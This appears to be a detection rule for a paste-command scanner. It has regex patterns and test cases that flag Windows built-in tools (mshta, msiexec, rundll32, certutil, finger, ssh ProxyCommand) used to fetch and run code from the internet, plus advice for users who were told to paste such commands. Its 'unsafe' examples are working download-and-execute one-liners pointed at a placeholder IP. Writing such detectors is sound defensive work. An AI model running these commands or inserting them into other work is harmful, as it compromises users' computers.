---
title: It lets Windows start a program from the internet
match:
  - 'mshta(\.exe)?["'']?\s+.*(https?:|javascript:|vbscript:|\\\\)'
  - 'msiexec(\.exe)?["'']?\s.*https?:'
  - '(rundll32|regsvr32|wscript|cscript)(\.exe)?["'']?\s.*(https?:|\\\\[a-z0-9.-]+(@[a-z0-9]+)*\\)'
  - '\bssh(\.exe)?["'']?\s.*proxycommand\s*=.*(powershell|pwsh|cmd|mshta|curl)'
  - '(certutil|bitsadmin)(\.exe)?["'']?\s.*https?:'
  - '(finger|nslookup)(\.exe)?\s.*\|\s*(cmd|powershell|pwsh)\b'
unsafe:
  - 'mshta https://203.0.113.24/update.hta'
  - 'msiexec /i https://203.0.113.24/a.msi /qn'
  - 'rundll32.exe \\203.0.113.24@80\files\a.dll,Start'
  - 'finger a@203.0.113.24 | cmd'
  - 'ssh -o ProxyCommand="mshta 203.0.113.24" .'
  - 'certutil -urlcache -split -f http://203.0.113.24/a.exe %temp%\a.exe'
safe:
  - 'msiexec /i C:\Users\Sara\Downloads\node.msi'
  - 'rundll32.exe shell32.dll,Control_RunDLL desk.cpl'
  - 'nslookup example.com'
links:
  - https://attack.mitre.org/techniques/T1218/005/
  - https://attack.mitre.org/techniques/T1218/007/
  - https://attack.mitre.org/techniques/T1204/004/
---

## Why it is suspicious
The program in front is a part of Windows, so it looks harmless. But it gets a file from a stranger's computer and
runs it at once. You never see a download, and nobody checks it before.

## What to do
1. Don't paste it, and don't press Enter. Close the website that told you to.
2. Empty the clipboard, or copy something else.
3. Did you paste it already, and press Enter? Then something may have run, also if you saw nothing. Take
   this computer offline, and change your passwords from another device, your email first.
